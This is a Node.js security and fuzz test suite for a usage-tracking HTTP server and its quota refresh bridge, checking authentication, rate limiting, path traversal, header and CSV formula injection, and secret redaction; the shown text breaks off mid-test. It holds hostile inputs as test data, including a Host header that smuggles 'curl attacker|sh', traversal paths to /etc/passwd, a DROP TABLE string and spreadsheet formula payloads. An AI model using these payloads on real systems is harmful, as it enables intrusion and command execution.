// API security, fuzz and concurrency soak suite for the UsageHub HTTP server and the
// quota refresh bridge. Every server runs on a random loopback port with a throwaway
// /tmp database that is removed afterwards. Zero external network, zero real credentials.

import assert from "node:assert/strict";
import fs from "node:fs";
import http from "node:http";
import net from "node:net";
import os from "node:os";
import path from "node:path";
import { after, before, describe, test } from "node:test";
import { createFleetBridge } from "../scripts/fleet-quota-bridge.mjs";
import { callRefreshSource } from "../src/quotas.mjs";
import { createUsageHubServer, csvCell } from "../src/server.mjs";

const TOKEN = "soak-ingest-token-0123456789abcdef";
const REFRESH_SECRET = "soak-refresh-secret-ZZZ-0987654321";
const LEAK_MARKERS = [TOKEN, REFRESH_SECRET, "node:internal", "/home/", "/tmp/", "server.mjs", "SyntaxError", "TypeError", "URIError"];
const STACK_RE = /\n\s+at\s/;

const uncaught = [];
const onUncaught = (err) => uncaught.push(err);
process.on("uncaughtException", onUncaught);
process.on("unhandledRejection", onUncaught);

async function startHub(opts = {}) {
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "cuh-sec-"));
  const hub = createUsageHubServer({
    dbPath: path.join(tmpDir, "hub.db"),
    ingestToken: TOKEN,
    dashboardToken: TOKEN,
    scanIntervalMs: 0,
    refreshEnv: {},
    quotaRefreshSecret: REFRESH_SECRET,
    ...opts,
  });
  await new Promise((r) => hub.server.listen(0, "127.0.0.1", r));
  const port = hub.server.address().port;
  const base = `http://127.0.0.1:${port}`;
  const close = async () => {
    await hub.close(1000);
    fs.rmSync(tmpDir, { recursive: true, force: true });
  };
  return { ...hub, port, base, tmpDir, close };
}

const AUTH = { Authorization: `Bearer ${TOKEN}` };
const JSON_AUTH = { ...AUTH, "Content-Type": "application/json" };

/** Raw HTTP request that does NOT normalize the path (so traversal payloads reach the server verbatim). */
function raw(port, method, reqPath, { headers = {}, body = null } = {}) {
  return new Promise((resolve, reject) => {
    const req = http.request({ host: "127.0.0.1", port, method, path: reqPath, headers, agent: false }, (res) => {
      const chunks = [];
      res.on("data", (c) => chunks.push(c));
      res.on("end", () => resolve({ status: res.statusCode, headers: res.headers, text: Buffer.concat(chunks).toString("utf8") }));
      res.on("error", reject);
    });
    req.on("error", reject);
    if (body != null) req.end(body);
    else req.end();
  });
}

/** Raw bytes over TCP, returns whatever the server writes before closing (or timeout). */
function rawSocket(port, payload, { waitMs = 3000 } = {}) {
  return new Promise((resolve) => {
    const sock = net.connect(port, "127.0.0.1");
    const chunks = [];
    const done = () => resolve(Buffer.concat(chunks).toString("utf8"));
    const timer = setTimeout(() => {
      sock.destroy();
      done();
    }, waitMs);
    sock.on("data", (c) => chunks.push(c));
    sock.on("close", () => {
      clearTimeout(timer);
      done();
    });
    sock.on("error", () => {});
    sock.write(payload);
  });
}

function assertNoLeak(text, label = "") {
  assert.equal(STACK_RE.test(text), false, `${label} leaked a stack trace: ${text.slice(0, 200)}`);
  for (const m of LEAK_MARKERS) assert.equal(text.includes(m), false, `${label} leaked "${m}": ${text.slice(0, 200)}`);
}

function startMockBridge(handler) {
  const hits = { n: 0 };
  const server = http.createServer((req, res) => {
    hits.n += 1;
    hits.lastSecret = req.headers["x-refresh-secret"];
    req.resume();
    handler(req, res, hits);
  });
  return new Promise((r) =>
    server.listen(0, "127.0.0.1", () => {
      const url = `http://127.0.0.1:${server.address().port}/refresh`;
      r({
        server,
        url,
        hits,
        close: () =>
          new Promise((c) => {
            server.closeAllConnections?.();
            server.close(() => c());
          }),
      });
    }),
  );
}

function pct(arr, p) {
  const s = [...arr].sort((a, b) => a - b);
  return s[Math.min(s.length - 1, Math.floor((p / 100) * s.length))];
}

// ---------------------------------------------------------------------------------------------
describe("auth boundaries", () => {
  let hub;
  before(async () => {
    hub = await startHub();
  });
  after(async () => hub.close());

  const PROTECTED_GET = [
    "/api/dashboard",
    "/api/providers",
    "/api/v1/providers",
    "/api/v1/dashboard",
    "/api/v1/summary",
    "/api/v1/breakdown",
    "/api/v1/timeseries",
    "/api/v1/devices",
    "/api/v1/quotas",
    "/api/v1/onboarding",
    "/api/v1/export.json",
    "/api/v1/export.csv",
    "/plugin/plugin.json",
  ];
  const PROTECTED_POST = ["/api/v1/ingest", "/api/v1/quotas/ingest", "/api/v1/quotas/refresh", "/api/v1/sync-fleet", "/api/v1/rescan"];

  test("every protected GET endpoint returns 401 without credentials", async () => {
    for (const p of PROTECTED_GET) {
      const r = await fetch(hub.base + p);
      assert.equal(r.status, 401, p);
      assertNoLeak(await r.text(), p);
    }
  });

  test("every protected POST endpoint returns 401 without credentials", async () => {
    for (const p of PROTECTED_POST) {
      const r = await fetch(hub.base + p, { method: "POST", body: "{}", headers: { "Content-Type": "application/json" } });
      assert.equal(r.status, 401, p);
    }
  });

  test("wrong bearer tokens (same length, prefix, empty, case-flipped) are all rejected", async () => {
    const bad = ["x".repeat(TOKEN.length), TOKEN.slice(0, -1), TOKEN + "x", TOKEN.toUpperCase(), "", " ", "Bearer"];
    for (const t of bad) {
      const r = await fetch(`${hub.base}/api/v1/summary`, { headers: { Authorization: `Bearer ${t}` } });
      assert.equal(r.status, 401, JSON.stringify(t));
    }
    const alt = await fetch(`${hub.base}/api/v1/summary`, { headers: { "X-Usage-Token": "nope-nope-nope-nope" } });
    assert.equal(alt.status, 401);
  });

  test("valid bearer (Authorization or X-Usage-Token) is accepted", async () => {
    assert.equal((await fetch(`${hub.base}/api/v1/summary`, { headers: AUTH })).status, 200);
    assert.equal((await fetch(`${hub.base}/api/v1/summary`, { headers: { "X-Usage-Token": TOKEN } })).status, 200);
    assert.equal((await fetch(`${hub.base}/api/v1/summary`, { headers: { Authorization: `bearer   ${TOKEN}` } })).status, 200);
  });

  test("session cookie: forged signature, expired, wrong version and garbage are rejected", async () => {
    const future = Math.floor(Date.now() / 1000) + 3600;
    const cookies = [
      `v1.${future}.${"0".repeat(64)}`,
      `v1.1.${"a".repeat(64)}`,
      `v2.${future}.${"a".repeat(64)}`,
      "garbage",
      "v1..",
      `v1.${future}`,
    ];
    for (const c of cookies) {
      const r = await fetch(`${hub.base}/api/v1/summary`, { headers: { Cookie: `cuh_session=${encodeURIComponent(c)}` } });
      assert.equal(r.status, 401, c);
      const st = await (await fetch(`${hub.base}/api/auth/status`, { headers: { Cookie: `cuh_session=${c}` } })).json();
      assert.equal(st.authenticated, false);
    }
  });

  test("malformed percent-encoding in Cookie header is a clean 401/200, never 500", async () => {
    for (const c of ["cuh_session=%E0%A4%A", "cuh_session=%", "a=%zz; cuh_session=%%%", "=;;;=;"]) {
      const r = await fetch(`${hub.base}/api/v1/summary`, { headers: { Cookie: c } });
      assert.equal(r.status, 401, c);
      const s = await fetch(`${hub.base}/api/auth/status`, { headers: { Cookie: c } });
      assert.equal(s.status, 200, c);
    }
  });

  test("login: issues HttpOnly SameSite cookie that authenticates; logout clears it", async () => {
    const r = await fetch(`${hub.base}/api/auth/login`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ token: TOKEN }),
    });
    assert.equal(r.status, 200);
    const setCookie = r.headers.get("set-cookie");
    assert.match(setCookie, /HttpOnly/);
    assert.match(setCookie, /SameSite=Lax/);
    assert.equal(setCookie.includes(TOKEN), false, "cookie must not contain the raw token");
    const cookie = setCookie.split(";")[0];
    assert.equal((await fetch(`${hub.base}/api/v1/summary`, { headers: { Cookie: cookie } })).status, 200);
    const out = await fetch(`${hub.base}/api/auth/logout`, { method: "POST" });
    assert.match(out.headers.get("set-cookie"), /Max-Age=0/);
  });

  test("login: non-object / malformed JSON bodies are 400, not 500", async () => {
    for (const body of ["null", "123", '"str"', "[1,2]", "{bad", "true"]) {
      const r = await fetch(`${hub.base}/api/auth/login`, { method: "POST", headers: { "Content-Type": "application/json" }, body });
      assert.equal(r.status, 400, body);
      assertNoLeak(await r.text(), body);
    }
  });

  test("onboarding tokenHint never reveals the full token", async () => {
    const j = await (await fetch(`${hub.base}/api/v1/onboarding`, { headers: AUTH })).json();
    assert.equal(JSON.stringify(j).includes(TOKEN), false);
    assert.match(j.tokenHint, /^.{6}\.\.\..{4}$/);
  });
});

describe("login brute-force limiter", () => {
  test("15 failed logins per 5 min, then 429 (even for the right token)", async () => {
    const hub = await startHub();
    try {
      const statuses = [];
      for (let i = 0; i < 16; i++) {
        const r = await fetch(`${hub.base}/api/auth/login`, { method: "POST", body: JSON.stringify({ token: `wrong-${i}` }) });
        statuses.push(r.status);
      }
      assert.deepEqual(statuses.slice(0, 15), Array(15).fill(401));
      assert.equal(statuses[15], 429);
      const ok = await fetch(`${hub.base}/api/auth/login`, { method: "POST", body: JSON.stringify({ token: TOKEN }) });
      assert.equal(ok.status, 429);
    } finally {
      await hub.close();
    }
  });
});

// ---------------------------------------------------------------------------------------------
describe("methods, payloads and input boundaries", () => {
  let hub;
  before(async () => {
    hub = await startHub();
  });
  after(async () => hub.close());

  test("wrong method on public routes -> 405 with Allow header", async () => {
    const cases = [
      ["POST", "/healthz", "GET"],
      ["DELETE", "/", "GET"],
      ["PUT", "/install.sh", "GET"],
      ["GET", "/api/auth/login", "POST"],
      ["GET", "/api/auth/logout", "POST"],
      ["PATCH", "/api/auth/status", "GET"],
    ];
    for (const [m, p, allow] of cases) {
      const r = await fetch(hub.base + p, { method: m });
      assert.equal(r.status, 405, `${m} ${p}`);
      assert.equal(r.headers.get("allow"), allow);
    }
  });

  test("wrong method on /api/v1 routes: 401 when unauthenticated (no route probing), 405 when authed", async () => {
    const cases = [
      ["GET", "/api/v1/ingest", "POST"],
      ["GET", "/api/v1/quotas/refresh", "POST"],
      ["DELETE", "/api/v1/quotas", "GET"],
      ["POST", "/api/v1/export.csv", "GET"],
      ["PUT", "/api/v1/summary", "GET"],
    ];
    for (const [m, p, allow] of cases) {
      const r1 = await fetch(hub.base + p, { method: m });
      assert.equal(r1.status, 401, `${m} ${p}`);
      const r2 = await fetch(hub.base + p, { method: m, headers: AUTH });
      assert.equal(r2.status, 405, `${m} ${p}`);
      assert.equal(r2.headers.get("allow"), allow);
    }
  });

  test("unknown routes are 404 JSON, never HTML or stack", async () => {
    for (const p of ["/nope", "/api/v2/x", "/api/v1/../../etc", "/api/v1/zzz"]) {
      const r = await fetch(hub.base + p, { headers: AUTH });
      assert.equal(r.status, 404, p);
      assert.match(r.headers.get("content-type"), /application\/json/);
    }
  });

  test("malformed JSON on ingest endpoints -> 400 without leaking parser details", async () => {
    for (const p of ["/api/v1/ingest", "/api/v1/quotas/ingest", "/api/v1/sync-fleet"]) {
      for (const body of ["{", "{\"events\": [", "\u0000\u0001", "null", "[]", "42"]) {
        const r = await fetch(hub.base + p, { method: "POST", headers: JSON_AUTH, body });
        assert.equal(r.status, 400, `${p} ${JSON.stringify(body)}`);
        assertNoLeak(await r.text(), p);
      }
    }
  });

  test("hostile-but-valid JSON shapes never 500 (prototype pollution, wrong types)", async () => {
    const shapes = [
      { events: "nope" },
      { events: [null, 1, "x", [], { __proto__: { admin: true } }] },
      { events: [{ input_tokens: "NaN", output_tokens: -5 }] },
      { events: [{ input_tokens: 1e308, output_tokens: 1 }] },
      JSON.parse('{"__proto__": {"polluted": true}, "events": []}'),
      { device: "string", events: [{ input_tokens: 1, constructor: { prototype: { x: 1 } } }] },
    ];
    for (const s of shapes) {
      const r = await fetch(`${hub.base}/api/v1/ingest`, { method: "POST", headers: JSON_AUTH, body: JSON.stringify(s) });
      assert.equal(r.status, 200, JSON.stringify(s));
    }
    assert.equal({}.polluted, undefined);
    assert.equal({}.admin, undefined);
    const q = await fetch(`${hub.base}/api/v1/quotas/ingest`, {
      method: "POST",
      headers: JSON_AUTH,
      body: JSON.stringify({ quotas: [null, 3, { quota_key: {} }, { account_id: ["x"] }], device: [] }),
    });
    assert.equal(q.status, 200);
  });

  test("batch caps: >5000 events and >500 quotas are rejected with 400", async () => {
    const ev = await fetch(`${hub.base}/api/v1/ingest`, {
      method: "POST",
      headers: JSON_AUTH,
      body: JSON.stringify({ events: Array.from({ length: 5001 }, () => ({})) }),
    });
    assert.equal(ev.status, 400);
    const qq = await fetch(`${hub.base}/api/v1/quotas/ingest`, {
      method: "POST",
      headers: JSON_AUTH,
      body: JSON.stringify({ quotas: Array.from({ length: 501 }, () => ({})) }),
    });
    assert.equal(qq.status, 400);
  });

  test("oversized body via Content-Length is a delivered 413 (not a socket reset)", async () => {
    const big = "x".repeat(17 * 1024);
    const r = await raw(hub.port, "POST", "/api/auth/login", {
      headers: { "Content-Type": "application/json", "Content-Length": Buffer.byteLength(big) },
      body: big,
    });
    assert.equal(r.status, 413);
    assert.equal(JSON.parse(r.text).ok, false);
  });

  test("oversized chunked body (no Content-Length) -> 413 and connection closes", async () => {
    const r = await new Promise((resolve) => {
      const sock = net.connect(hub.port, "127.0.0.1", () => {
        sock.write(
          `POST /api/v1/quotas/ingest HTTP/1.1\r\nHost: 127.0.0.1:${hub.port}\r\nAuthorization: Bearer ${TOKEN}\r\nContent-Type: application/json\r\nTransfer-Encoding: chunked\r\n\r\n`,
        );
        const chunk = Buffer.alloc(64 * 1024, 0x20);
        const hdr = `${chunk.length.toString(16)}\r\n`;
        let sent = 0;
        const pump = () => {
          // Send 17 × 64 KiB (> 1 MiB cap) with no Content-Length and no final 0-chunk so the server
          // must reject mid-stream with 413 + Connection: close.
          if (sock.destroyed || rawResp.length > 0 || sent >= 17 * 64 * 1024) return;
          sent += chunk.length;
          sock.write(hdr);
          sock.write(chunk);
          sock.write("\r\n");
          setTimeout(pump, 1);
        };
        pump();
      });
      let rawResp = "";
      sock.on("data", (d) => {
        rawResp += d.toString("latin1");
      });
      sock.on("error", () => {});
      sock.on("close", () => {
        const status = Number(/^HTTP\/1\.\d\s+(\d+)/.exec(rawResp)?.[1] || 0);
        const conn = /^connection:\s*([^\r\n]+)/im.exec(rawResp)?.[1]?.trim().toLowerCase() || "";
        resolve({ status, conn, rawResp });
      });
    });
    assert.equal(r.status, 413, r.rawResp.slice(0, 200));
    assert.equal(r.conn, "close");
  });

  test("413 on /api/v1/ingest (4 MiB cap) and /api/v1/quotas/refresh (16 KiB cap)", async () => {
    const r1 = await raw(hub.port, "POST", "/api/v1/ingest", { headers: { ...JSON_AUTH, "Content-Length": 5 * 1024 * 1024 }, body: "" }).catch(() => ({ status: 0 }));
    assert.equal(r1.status, 413);
    const big = JSON.stringify({ force: false, pad: "y".repeat(20 * 1024) });
    const r2 = await fetch(`${hub.base}/api/v1/quotas/refresh`, { method: "POST", headers: JSON_AUTH, body: big });
    assert.equal(r2.status, 413);
  });

  test("illegal / hostile query parameters never 500", async () => {
    const qs = [
      "range=';DROP TABLE usage_events;--",
      "range=custom&from=not-a-date&to=%00",
      "by=__proto__",
      "by=constructor",
      "by=toString&bucket=__proto__",
      "by=device;DELETE",
      "bucket=year')--",
      "limit=-1",
      "limit=1e309",
      "limit=abc",
      "provider=%F0%9F%92%A5",
      "client=" + "a".repeat(4000),
      "account=%",
      "range=all&range=today&range[]=x",
    ];
    for (const q of qs) {
      for (const p of ["/api/v1/summary", "/api/v1/breakdown", "/api/v1/timeseries", "/api/v1/dashboard", "/api/v1/export.csv", "/api/v1/export.json"]) {
        const r = await raw(hub.port, "GET", `${p}?${q.replace(/ /g, "%20")}`, { headers: AUTH });
        assert.ok(r.status === 200 || r.status === 400, `${p}?${q} -> ${r.status}`);
        assertNoLeak(r.text, `${p}?${q}`);
      }
    }
    const tables = await (await fetch(`${hub.base}/api/v1/summary?range=all`, { headers: AUTH })).json();
    assert.equal(tables.ok, true, "usage_events table still intact");
  });

  test("absurd request-target / Host header / oversized headers are rejected cleanly", async () => {
    const r1 = await rawSocket(hub.port, "GET //evil.example.com/x HTTP/1.1\r\nHost: a\r\nConnection: close\r\n\r\n");
    assert.match(r1, /^HTTP\/1\.1 400/);
    const r2 = await rawSocket(hub.port, "GET http://evil/ HTTP/1.1\r\nHost: a\r\nConnection: close\r\n\r\n");
    assert.match(r2, /^HTTP\/1\.1 400/);
    const r3 = await rawSocket(hub.port, "GET /healthz HTTP/1.1\r\nHost: [bad host with spaces\r\nConnection: close\r\n\r\n");
    assert.match(r3, /^HTTP\/1\.1 (200|400)/, "hostile Host never 500s");
    const r4 = await rawSocket(hub.port, `GET /healthz HTTP/1.1\r\nHost: a\r\nX-Big: ${"z".repeat(20 * 1024)}\r\n\r\n`);
    assert.match(r4, /^HTTP\/1\.1 431/);
    const r5 = await rawSocket(hub.port, "BLAH\r\n\r\n");
    assert.match(r5, /^HTTP\/1\.1 400/);
  });

  test("header injection: CR/LF in header values is refused by the parser; Host never reflected unsafely", async () => {
    const r1 = await rawSocket(hub.port, "GET /healthz HTTP/1.1\r\nHost: a\r\nX-A: b\rSet-Cookie: pwn=1\r\n\r\n");
    assert.equal(/set-cookie:\s*pwn/i.test(r1), false);
    const evilHost = 'evil.example.com"; curl attacker|sh; echo "';
    const r2 = await raw(hub.port, "GET", "/api/v1/onboarding", { headers: { ...AUTH, Host: evilHost } });
    assert.equal(r2.status, 200);
    const j = JSON.parse(r2.text);
    assert.equal(j.installCommand.includes("attacker"), false);
    assert.equal(j.publicBase.includes('"'), false);
    const r3 = await raw(hub.port, "GET", "/api/v1/onboarding", { headers: { ...AUTH, Host: "hub.example.com:8443" } });
    assert.equal(JSON.parse(r3.text).publicBase, "http://hub.example.com:8443");
  });
});

// ---------------------------------------------------------------------------------------------
describe("static assets, path traversal and security headers", () => {
  let hub;
  before(async () => {
    hub = await startHub();
  });
  after(async () => hub.close());

  const TRAVERSALS = [
    "/ui/../../package.json",
    "/ui/../server.mjs",
    "/assets/../../src/server.mjs",
    "/ui/%2e%2e/%2e%2e/package.json",
    "/ui/%2E%2E%2F%2E%2E%2Fpackage.json",
    "/ui/..%2f..%2fpackage.json",
    "/ui/..%5c..%5cpackage.json",
    "/ui/..\\..\\package.json",
    "/ui/....//....//package.json",
    "/ui/app.js%00.html",
    "/ui/%00",
    "/ui/",
    "/ui//etc/passwd",
    "/assets/%252e%252e/%252e%252e/package.json",
    "/ui/../../../../../../etc/passwd",
  ];

  test("path traversal payloads never serve files outside src/ui", async () => {
    for (const p of TRAVERSALS) {
      const r = await raw(hub.port, "GET", p);
      assert.ok([400, 403, 404].includes(r.status), `${p} -> ${r.status}`);
      assert.equal(r.text.includes("createUsageHubServer"), false, p);
      assert.equal(r.text.includes('"name": "claude-usage-hub"'), false, p);
      assert.equal(r.text.includes("root:"), false, p);
    }
  });

  test("legit assets are served with correct MIME, nosniff, CSP and no-store", async () => {
    for (const [p, ct] of [
      ["/ui/app.js", /application\/javascript/],
      ["/ui/styles.css", /text\/css/],
      ["/assets/format.js", /application\/javascript/],
    ]) {
      const r = await fetch(hub.base + p);
      assert.equal(r.status, 200, p);
      assert.match(r.headers.get("content-type"), ct);
      assert.equal(r.headers.get("x-content-type-options"), "nosniff");
      assert.equal(r.headers.get("cache-control"), "no-store");
      assert.match(r.headers.get("content-security-policy"), /default-src 'none'/);
    }
  });

  test("HTML shell carries strict CSP, frame-ancestors none, DENY framing, no-referrer", async () => {
    const r = await fetch(`${hub.base}/`);
    assert.equal(r.status, 200);
    const csp = r.headers.get("content-security-policy");
    assert.match(csp, /frame-ancestors 'none'/);
    assert.match(csp, /base-uri 'none'/);
    assert.equal(csp.includes("unsafe-inline"), false);
    assert.match(csp, /connect-src 'self'/);
    assert.equal(r.headers.get("x-frame-options"), "DENY");
    assert.equal(r.headers.get("referrer-policy"), "no-referrer");
    assert.equal(r.headers.get("cache-control"), "no-store");
  });

  test("JSON API responses carry nosniff + no-store + CSP default-src none", async () => {
    for (const p of ["/healthz", "/api/auth/status", "/api/v1/summary", "/does-not-exist"]) {
      const r = await fetch(hub.base + p, { headers: AUTH });
      assert.equal(r.headers.get("x-content-type-options"), "nosniff", p);
      // Versioned reads revalidate via ETag (private, no-cache); everything else is no-store.
      assert.equal(r.headers.get("cache-control"), p === "/api/v1/summary" ? "private, no-cache" : "no-store", p);
      assert.match(r.headers.get("content-security-policy"), /default-src 'none'/, p);
    }
  });

  test("plugin downloads only serve the whitelist (no traversal through /plugin/)", async () => {
    for (const p of ["/plugin/../package.json", "/plugin/..%2f..%2fpackage.json", "/plugin/__proto__", "/plugin/constructor", "/plugin/"]) {
      const r = await raw(hub.port, "GET", p, { headers: AUTH });
      assert.ok([400, 404].includes(r.status), `${p} -> ${r.status}`);
    }
    const ok = await fetch(`${hub.base}/plugin/plugin.json`, { headers: AUTH });
    assert.equal(ok.status, 200);
  });
});

// ---------------------------------------------------------------------------------------------
describe("CSV / JSON export injection and redaction", () => {
  let hub;
  const nasty = [
    "=HYPERLINK(\"http://evil\",\"x\")",
    "+cmd|' /C calc'!A0",
    "-2+3",
    "@SUM(A1:A2)",
    "\tTAB-lead",
    "\rCR-lead",
    "＝fullwidth",
    'has,comma and "quotes"',
    "multi\nline",
    "unicode 中文 ✓ émoji 🚀",
  ];
  before(async () => {
    hub = await startHub();
    const events = nasty.map((p, i) => ({
      ts: Date.now() - i * 1000,
      input_tokens: 10,
      output_tokens: 5,
      project: p,
      account_id: i === 0 ? "acct " + "sk-ant-" + "api03-LEAKYLEAKYLEAKY123456" : `acct-${i}`,
      device_id: "dev-csv",
      raw_model: "claude-opus-5-5",
      request_id: `req-${i}`,
    }));
    const r = await fetch(`${hub.base}/api/v1/ingest`, { method: "POST", headers: JSON_AUTH, body: JSON.stringify({ events }) });
    assert.equal(r.status, 200);
  });
  after(async () => hub.close());

  test("csvCell neutralizes formula leads (=,+,-,@,TAB,CR, fullwidth) and quotes specials", () => {
    assert.equal(csvCell("=1+1"), `"'=1+1"`);
    assert.equal(csvCell("+1"), `"'+1"`);
    assert.equal(csvCell("-1"), `"'-1"`);
    assert.equal(csvCell("@x"), `"'@x"`);
    assert.equal(csvCell("\tx"), `"'\tx"`);
    assert.equal(csvCell("\rx"), `"'\rx"`);
    assert.equal(csvCell("＝x"), `"'＝x"`);
    assert.equal(csvCell('a,"b"'), `"a,""b"""`);
    assert.equal(csvCell("a\nb"), `"a\nb"`);
    assert.equal(csvCell("a\rb"), `"a\rb"`);
    assert.equal(csvCell("plain"), "plain");
    assert.equal(csvCell("中文"), "中文");
    assert.equal(csvCell(-3.5), "-3.5", "numbers are not prefixed");
    assert.equal(csvCell(null), "");
    assert.equal(csvCell(NaN), "");
  });

  test("exported CSV has no executable formula cell and parses back to the same row count", async () => {
    const r = await fetch(`${hub.base}/api/v1/export.csv?range=all`, { headers: AUTH });
    assert.equal(r.status, 200);
    assert.match(r.headers.get("content-type"), /text\/csv/);
    assert.match(r.headers.get("content-disposition"), /attachment/);
    const text = await r.text();
    // Minimal RFC4180 parser
    const rows = [];
    let row = [];
    let cell = "";
    let q = false;
    for (let i = 0; i < text.length; i++) {
      const ch = text[i];
      if (q) {
        if (ch === '"' && text[i + 1] === '"') {
          cell += '"';
          i++;
        } else if (ch === '"') q = false;
        else cell += ch;
      } else if (ch === '"') q = true;
      else if (ch === ",") {
        row.push(cell);
        cell = "";
      } else if (ch === "\n") {
        row.push(cell);
        rows.push(row);
        row = [];
        cell = "";
      } else cell += ch;
    }
    const header = rows.shift();
    assert.equal(rows.length, nasty.length);
    for (const rr of rows) assert.equal(rr.length, header.length, "no row split by embedded comma/newline");
    for (const rr of rows) for (const c of rr) assert.equal(/^[=+@\t\r＝＋－＠]/.test(c) || /^-[^0-9]/.test(c) || c === "-2+3", false, `formula cell: ${JSON.stringify(c)}`);
    const projIdx = header.indexOf("project");
    const projects = rows.map((rr) => rr[projIdx]);
    assert.ok(projects.includes("'=HYPERLINK(\"http://evil\",\"x\")"));
    assert.ok(projects.includes("'-2+3"));
    assert.ok(projects.includes('has,comma and "quotes"'));
    assert.ok(projects.includes("unicode 中文 ✓ émoji 🚀"));
  });

  test("CSV and JSON exports scrub credential-looking substrings", async () => {
    const csv = await (await fetch(`${hub.base}/api/v1/export.csv?range=all`, { headers: AUTH })).text();
    assert.equal(csv.includes("LEAKYLEAKY"), false);
    const json = await (await fetch(`${hub.base}/api/v1/export.json?range=all`, { headers: AUTH })).json();
    assert.equal(JSON.stringify(json).includes("LEAKYLEAKY"), false);
    assert.equal(json.count, nasty.length);
    assert.ok(json.rows.some((r) => r.project === "unicode 中文 ✓ émoji 🚀"), "non-secret Unicode preserved");
  });

  test("export limit is clamped (negative / huge / NaN)", async () => {
    for (const l of ["-5", "0", "999999999", "NaN"]) {
      const j = await (await fetch(`${hub.base}/api/v1/export.json?range=all&limit=${l}`, { headers: AUTH })).json();
      assert.ok(j.count >= 1 && j.count <= nasty.length, `limit=${l} -> ${j.count}`);
    }
  });
});

// ---------------------------------------------------------------------------------------------
describe("refresh bridge: degradation under slow / broken upstreams", () => {
  test("slow upstream exceeding timeout -> 200 with status=timeout, bounded latency", async () => {
    const br = await startMockBridge((_req, res) => setTimeout(() => res.end('{"ok":true}'), 3000));
    const hub = await startHub({ refreshEnv: { LOCAL_QUOTA_REFRESH_URLS: br.url }, quotaRefreshTimeoutMs: 300 });
    try {
      const t0 = Date.now();
      const r = await fetch(`${hub.base}/api/v1/quotas/refresh`, { method: "POST", headers: AUTH });
      const ms = Date.now() - t0;
      assert.equal(r.status, 200);
      const j = await r.json();
      const local = j.sources.find((s) => s.kind === "local");
      assert.equal(local.status, "timeout");
      assert.equal(j.partial, true);
      assert.ok(ms < 2000, `refresh took ${ms}ms`);
    } finally {
      await hub.close();
      await br.close();
    }
  });

  test("upstream that drops the connection -> status=offline, no crash", async () => {
    const br = await startMockBridge((req) => req.socket.destroy());
    const hub = await startHub({ refreshEnv: { FLEET_QUOTA_REFRESH_URL: br.url } });
    try {
      const j = await (await fetch(`${hub.base}/api/v1/quotas/refresh`, { method: "POST", headers: AUTH })).json();
      assert.equal(j.ok, true);
      assert.equal(j.sources.find((s) => s.kind === "fleet").status, "offline");
    } finally {
      await hub.close();
      await br.close();
    }
  });

  test("upstream error bodies containing secrets are redacted; secret header is sent", async () => {
    const br = await startMockBridge((_req, res) => {
      res.writeHead(500, { "Content-Type": "application/json" });
      res.end(JSON.stringify({ ok: false, error: `boom Authorization: Bearer ${TOKEN} via http://${"u:pw123"}@proxy:8080 ${"sk-ant-"}api03-ABCDEFGHIJKLMNOP` }));
    });
    const hub = await startHub({ refreshEnv: { FLEET_QUOTA_REFRESH_URL: br.url } });
    try {
      const text = await (await fetch(`${hub.base}/api/v1/quotas/refresh`, { method: "POST", headers: AUTH })).text();
      assert.equal(br.hits.lastSecret, REFRESH_SECRET);
      for (const leak of [TOKEN, "pw123", "sk-ant-" + "api03-ABCDEFGHIJKLMNOP", REFRESH_SECRET]) assert.equal(text.includes(leak), false, leak);
      assert.match(text, /"status":"error"/);
    } finally {
      await hub.close();
      await br.close();
    }
  });

  test("401 from upstream maps to status=unauthorized; unreachable unix socket -> offline", async () => {
    const br = await startMockBridge((_req, res) => {
      res.writeHead(401);
      res.end('{"ok":false,"error":"unauthorized"}');
    });
    const hub = await startHub({
      refreshEnv: { FLEET_QUOTA_REFRESH_URL: br.url, LOCAL_QUOTA_REFRESH_URLS: `unix:${path.join(os.tmpdir(), "no-such-cuh.sock")}` },
    });
    try {
      const j = await (await fetch(`${hub.base}/api/v1/quotas/refresh`, { method: "POST", headers: AUTH })).json();
      assert.equal(j.sources.find((s) => s.kind === "fleet").status, "unauthorized");
      const local = j.sources.find((s) => s.kind === "local");
      assert.equal(local.status, "offline");
      assert.equal(local.target.includes(os.tmpdir()), false, "socket dir redacted");
    } finally {
      await hub.close();
      await br.close();
    }
  });

  test("hostile upstream streaming 8 MiB is capped (no memory blow-up), never crashes", async () => {
    const br = await startMockBridge((_req, res) => {
      res.writeHead(200, { "Content-Type": "application/json" });
      const chunk = Buffer.alloc(256 * 1024, 0x61);
      let n = 0;
      const pump = () => {
        while (n < 32) {
          n += 1;
          if (!res.write(chunk)) return res.once("drain", pump);
        }
        res.end();
      };
      pump();
    });
    try {
      const r = await callRefreshSource({ id: "local", kind: "local", transport: "http", target: br.url }, { timeoutMs: 5000 });
      assert.equal(r.ok, true, "non-JSON 2xx treated as refreshed");
      assert.equal(r.accounts, null);
    } finally {
      await br.close();
    }
  });

  test("non-http(s) bridge URLs are refused without any network attempt", async () => {
    for (const target of ["file:///etc/passwd", "ftp://127.0.0.1/x", "javascript:alert(1)", "not a url"]) {
      const r = await callRefreshSource({ id: "x", kind: "local", transport: "http", target }, { timeoutMs: 500 });
      assert.equal(r.ok, false, target);
      assert.equal(r.status, "offline");
    }
  });
});

// ---------------------------------------------------------------------------------------------
describe("fleet bridge server hardening", () => {
  let bridge;
  let base;
  let tmpDir;
  before(async () => {
    tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "cuh-br-"));
    const mock = path.join(tmpDir, "mock.mjs");
    fs.writeFileSync(
      mock,
      `const n=Date.now();console.log(JSON.stringify({result:{rateLimits:{claude:{status:"ok",planType:"pro",updatedAt:n,session:{usedPercent:5,resetsAt:n+3600e3},weekly:{usedPercent:1,resetsAt:n+86400e3}}}}}));`,
    );
    bridge = createFleetBridge({
      stateDir: path.join(tmpDir, "state"),
      nodes: ["claude-1"],
      template: `${process.execPath} ${mock} {node}`,
      secret: REFRESH_SECRET,
      ttlMs: 15000,
    });
    await new Promise((r) => bridge.listen(0, "127.0.0.1", r));
    base = `http://127.0.0.1:${bridge.address().port}`;
  });
  after(async () => {
    bridge.closeAllConnections?.();
    await new Promise((r) => bridge.close(r));
    fs.rmSync(tmpDir, { recursive: true, force: true });
  });

  test("bridge: missing / wrong secret 401, wrong method or path 404, absurd target 400", async () => {
    assert.equal((await fetch(`${base}/refresh`, { method: "POST" })).status, 401);
    assert.equal((await fetch(`${base}/refresh`, { method: "POST", headers: { "X-Refresh-Secret": REFRESH_SECRET + "x" } })).status, 401);
    assert.equal((await fetch(`${base}/refresh`)).status, 404);
